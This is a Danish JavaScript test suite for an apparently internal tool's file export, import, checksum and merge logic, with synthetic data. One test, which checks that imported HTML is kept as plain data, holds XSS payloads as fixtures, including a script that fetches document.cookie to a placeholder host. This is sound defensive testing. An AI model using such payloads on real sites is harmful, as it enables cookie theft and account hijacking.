// BYG-1507: Gevinstprøvens prøvefil (apps/gevinstproeven/public/js/fil.mjs) efter MAALESAET.md v1 §13 og Sirius' afgørelse C,
// med acceptprøverne for eksport, genimport, ændret kontrolsum, ugyldige filer og HTML som data. Data er syntetiske.
import { test } from "node:test";
import assert from "node:assert/strict";
import { kanonisk, lavFil, filTekst, laesFil, flet, vaelgIndkommende, kontrolsum, filnavn } from "../apps/gevinstproeven/public/js/fil.mjs";
import { beregn } from "../apps/gevinstproeven/public/js/regn.mjs";
import { gennemfoert, opgave, proeve } from "./gevinstproeven-data.mjs";

const NU = "2026-03-02T10:00:00.000Z";
const gem = async (pr) => filTekst(await lavFil(pr, NU));

test("deterministisk serialisering: sorterede nøgler, ingen mellemrum, NFC", () => {
  assert.equal(kanonisk({ b: 1, a: [true, null, "x"], c: { e: 2.5, d: "" } }), '{"a":[true,null,"x"],"b":1,"c":{"d":"","e":2.5}}');
  assert.equal(kanonisk("å"), kanonisk("å"), "samme tegn i to Unicode-former giver samme bytes");
  assert.throws(() => kanonisk({ x: Number.NaN }));
});

test("kontrolsummen dækker ikke exportedAt og toolVersion: samme prøve giver samme sum ved hver eksport", async () => {
  const pr = gennemfoert();
  const a = await lavFil(pr, NU);
  const b = await lavFil(pr, "2026-04-01T08:00:00.000Z");
  assert.equal(a.integrity.digest, b.integrity.digest);
  assert.match(a.integrity.digest, /^[0-9a-f]{64}$/);
  assert.deepEqual(Object.keys(a), ["schemaVersion", "methodVersion", "toolVersion", "trialId", "createdAt", "exportedAt", "payload", "integrity"]);
  assert.equal(await kontrolsum({ ...a, toolVersion: "9.9.9" }), a.integrity.digest);
});

test("H · eksport og genimport: samme data og samme beregning", async () => {
  const pr = gennemfoert();
  const r = await laesFil(await gem(pr));
  assert.equal(r.ok, true, JSON.stringify(r.fejl));
  assert.deepEqual(r.proeve.payload, pr.payload);
  assert.deepEqual(beregn(r.proeve.payload), beregn(pr.payload));
  assert.equal(r.proeve.trialId, pr.trialId);
});

test("H · ændret indhold uden ny kontrolsum afvises", async () => {
  const f = JSON.parse(await gem(gennemfoert()));
  f.payload.opgaver[0].udfoerelse += 1;
  const r = await laesFil(JSON.stringify(f));
  assert.equal(r.ok, false);
  assert.match(r.fejl[0], /Kontrolsummen passer ikke/);
  // En ændret sum afvises også.
  const g = JSON.parse(await gem(gennemfoert()));
  g.integrity.digest = "0".repeat(64);
  assert.match((await laesFil(JSON.stringify(g))).fejl[0], /Kontrolsummen passer ikke/);
});

test("H · ugyldige filer afvises med en grund: JSON, skemaversion, metodeversion, ukendte felter og datatyper", async () => {
  const god = JSON.parse(await gem(gennemfoert()));
  const medSum = async (f) => { f.integrity.digest = await kontrolsum(f); return JSON.stringify(f); };
  const tilfaelde = [
    ["ikke JSON", "{ikke json", /ikke gyldig JSON/],
    ["en liste", "[]", /ikke en prøvefil/],
    ["ukendt skemaversion", JSON.stringify({ ...god, schemaVersion: 2 }), /skemaversion 2/],
    ["skemaversion som tekst", JSON.stringify({ ...god, schemaVersion: "1" }), /skemaversion "1"/],
    ["ukendt metodeversion", JSON.stringify({ ...god, methodVersion: "2.0" }), /metodeversion "2.0"/],
    ["metodeversion 1.0 regnes ikke om efter 1.1", JSON.stringify({ ...god, methodVersion: "1.0" }), /metodeversion "1\.0"\. Denne version af redskabet regner efter metodeversion 1\.1/],
    ["ukendt felt øverst", JSON.stringify({ ...god, resultat: { gevinst: 99 } }), /ikke kender: resultat/],
    ["manglende felt", JSON.stringify((({ exportedAt, ...x }) => x)(god)), /mangler feltet exportedAt/],
    ["tekst i et tidsfelt", await medSum({ ...structuredClone(god), payload: { ...god.payload, opgaver: [{ ...god.payload.opgaver[0], kontrol: "4" }, ...god.payload.opgaver.slice(1)] } }), /^Opgaven fra 5\. januar 2026 uden AI, medarbejder A: kontroltiden skal være et tal eller tomt\.$/m],
    ["ukendt felt i en opgave", await medSum({ ...structuredClone(god), payload: { ...god.payload, opgaver: [{ ...god.payload.opgaver[0], navn: "Hanne" }, ...god.payload.opgaver.slice(1)] } }), /^Opgaven fra 5\. januar 2026 uden AI, medarbejder A: feltet «navn» er et felt, redskabet ikke kender\.$/m],
    ["fejl på en ukontrolleret opgave", await medSum({ ...structuredClone(god), payload: { ...god.payload, opgaver: [{ ...god.payload.opgaver[0], kontrolleret: false, fejl: true }, ...god.payload.opgaver.slice(1)] } }), /kun registreres på en kontrolleret opgave/],
    ["samme opgave-id to gange", await medSum({ ...structuredClone(god), payload: { ...god.payload, opgaver: [god.payload.opgaver[0], ...god.payload.opgaver] } }), /står to gange/],
    ["et resultatfelt i payload", await medSum({ ...structuredClone(god), payload: { ...god.payload, gevinst: 1000 } }), /^Feltet «gevinst» er et felt, redskabet ikke kender\.$/m],
  ];
  for (const [navn, tekst, forventet] of tilfaelde) {
    const r = await laesFil(tekst);
    assert.equal(r.ok, false, navn);
    assert.match(r.fejl.join("\n"), forventet, navn);
  }
});

test("afvisningerne bruger feltets navn fra skærmen, når det kendes, og aldrig en intern sti (Harukis forslag 7)", async () => {
  const god = JSON.parse(await gem(gennemfoert()));
  god.payload.opgaver[1].kontrol = -1;
  god.payload.perioder.uden.fra = "5. januar";
  god.integrity.digest = await kontrolsum(god);
  const r = await laesFil(JSON.stringify(god), { feltnavn: (sti) => ({ "perioder.uden.fra": "Målingen uden AI begynder" })[sti] || "" });
  assert.equal(r.ok, false);
  assert.ok(r.fejl.includes("Målingen uden AI begynder skal være en dato (ÅÅÅÅ-MM-DD)."), r.fejl.join("\n"));
  assert.ok(r.fejl.includes("Opgaven fra 6. januar 2026 uden AI, medarbejder B: kontroltiden må ikke være negativ."), r.fejl.join("\n"));
  assert.ok(!r.fejl.some((x) => /payload|\[\d+\]/.test(x)), "ingen interne stier");
  // Valg 8 (Sirius): en tid over et døgn afvises ikke.
  const lang = JSON.parse(await gem(gennemfoert()));
  lang.payload.opgaver[1].udfoerelse = 2000;
  lang.integrity.digest = await kontrolsum(lang);
  assert.equal((await laesFil(JSON.stringify(lang))).ok, true);
});

test("filnavnet skriver æ, ø og å som ae, oe og aa (Harukis forslag 6)", () => {
  const pr = gennemfoert();
  pr.payload.anvendelse.loesning = "Syntetisk prøve H1 på Ærø";
  assert.equal(filnavn(pr), "gevinstproeven-syntetisk-proeve-h1-paa-aeroe-11111111.json");
});

test("H · importeret HTML eller scripttekst er data: den gemmes og læses ordret som tekst", async () => {
  const pr = gennemfoert();
  const farlig = '<img src=x onerror="alert(1)"><script>fetch("https://eksempel.invalid/?d="+document.cookie)</script>';
  pr.payload.andreAendringer = farlig;
  pr.payload.anvendelse.loesning = "<img src=x onerror=alert(1)>";
  pr.payload.holdeOpMed = "</textarea><svg onload=alert(2)>";
  const r = await laesFil(await gem(pr));
  assert.equal(r.ok, true, JSON.stringify(r.fejl));
  assert.equal(r.proeve.payload.andreAendringer, farlig);
  assert.equal(r.proeve.payload.anvendelse.loesning, "<img src=x onerror=alert(1)>");
  assert.equal(r.proeve.payload.holdeOpMed, "</textarea><svg onload=alert(2)>");
});

test("delfiler: nye opgaver lægges til uden dobbelttælling; ved konflikt beholdes hovedprøven, og den ansvarlige kan vælge (S4)", async () => {
  const hoved = proeve([opgave("uden", "2026-01-06", "A", [10, 2, 0])]);
  const del = structuredClone(hoved);
  del.payload.opgaver.push(opgave("uden", "2026-01-07", "B", [11, 2, 0]), opgave("uden", "2026-01-08", "C", [12, 2, 0]));
  const r = flet(hoved, del, NU);
  assert.equal(r.ok, true, JSON.stringify(r.fejl));
  assert.deepEqual([r.tilfoejet, r.uaendret, r.konflikter.length], [2, 1, 0]);
  assert.equal(r.proeve.payload.opgaver.length, 3);
  assert.equal(hoved.payload.opgaver.length, 1, "den åbne prøve ændres ikke, før resultatet tages i brug");
  // Samme delfil igen: intet nyt.
  const igen = flet(r.proeve, del, NU);
  assert.deepEqual([igen.tilfoejet, igen.uaendret], [0, 3]);
  // En anden udgave af en opgave overskriver ikke hovedprøven, heller ikke når dens tidsstempel er nyere.
  const rettet = structuredClone(del);
  rettet.payload.opgaver[1] = { ...rettet.payload.opgaver[1], udfoerelse: 15, opdateret: "2027-01-01T00:00:00.000Z" };
  const s = flet(r.proeve, rettet, NU);
  assert.equal(s.konflikter.length, 1);
  assert.equal(s.proeve.payload.opgaver.find((o) => o.id === rettet.payload.opgaver[1].id).udfoerelse, 11, "hovedprøvens udgave er beholdt");
  assert.equal(s.konflikter[0].indkommende.udfoerelse, 15);
  // Den ansvarlige vælger den indkommende.
  const valgt = vaelgIndkommende(s.proeve, s.konflikter[0].indkommende);
  assert.equal(valgt.ok, true);
  assert.equal(valgt.proeve.payload.opgaver.find((o) => o.id === rettet.payload.opgaver[1].id).udfoerelse, 15);
  // Harukis forslag 5: en opgave, den ansvarlige har slettet, kommer ikke igen med næste delfil.
  const efterSletning = structuredClone(r.proeve);
  const slettetId = del.payload.opgaver[2].id;
  efterSletning.payload.opgaver = efterSletning.payload.opgaver.filter((o) => o.id !== slettetId);
  efterSletning.payload.slettet.push(slettetId);
  const t = flet(efterSletning, del, NU);
  assert.deepEqual([t.tilfoejet, t.slettede], [0, 1]);
  assert.ok(!t.proeve.payload.opgaver.some((o) => o.id === slettetId));
  // Harukis fund 7: en sletning i den indkommende fil følger med. Den ældre fil har opgaven; den nyere har slettet den.
  const u = flet(r.proeve, efterSletning, NU);
  assert.equal(u.fjernet, 1);
  // Sirius' tillæg til §11: fletningen siger, hvilke registreringer den fjerner, så de kan vises før importen.
  assert.deepEqual(u.fjernede.map((o) => o.id), [slettetId]);
  // Haruki 7/12, forslag 1: minuttallet følger med, så to registreringer samme dag hos samme medarbejder kan skelnes.
  assert.ok(u.fjernede.every((o) => o.minutter === null || typeof o.minutter === "number"));
  assert.equal(typeof u.fjernede[0].minutter, "number");
  assert.ok(!u.proeve.payload.opgaver.some((o) => o.id === slettetId), "den slettede er væk");
  assert.ok(u.proeve.payload.slettet.includes(slettetId), "og sletningen huskes");
  // En anden prøve kan ikke lægges til.
  assert.equal(flet(hoved, { ...del, trialId: "99999999-2222-4333-8444-555555555555" }, NU).ok, false);
});

